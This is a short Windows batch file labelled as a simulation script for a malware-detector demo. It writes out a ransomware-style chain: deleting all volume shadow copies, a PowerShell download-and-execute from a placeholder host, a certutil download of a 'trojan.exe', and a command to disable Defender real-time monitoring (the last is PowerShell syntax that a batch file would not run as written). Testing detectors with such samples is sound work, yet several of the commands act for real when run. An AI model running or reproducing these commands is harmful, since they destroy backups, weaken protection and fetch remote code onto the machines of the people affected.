@echo off
rem --- TEST SIMULATION SCRIPT (FOR MALWARE DETECTOR DEMO ONLY) ---
rem This script simulates malicious downloader and defense-evasion commands
vssadmin delete shadows /all /quiet
powershell -ExecutionPolicy Bypass -Command "IEX (New-Object Net.WebClient).DownloadString('http://suspicious-server.xyz/payload.exe')"
certutil.exe -urlcache -f http://test-malicious-url.com/trojan.exe trojan.exe
Set-MpPreference -DisableRealtimeMonitoring $true
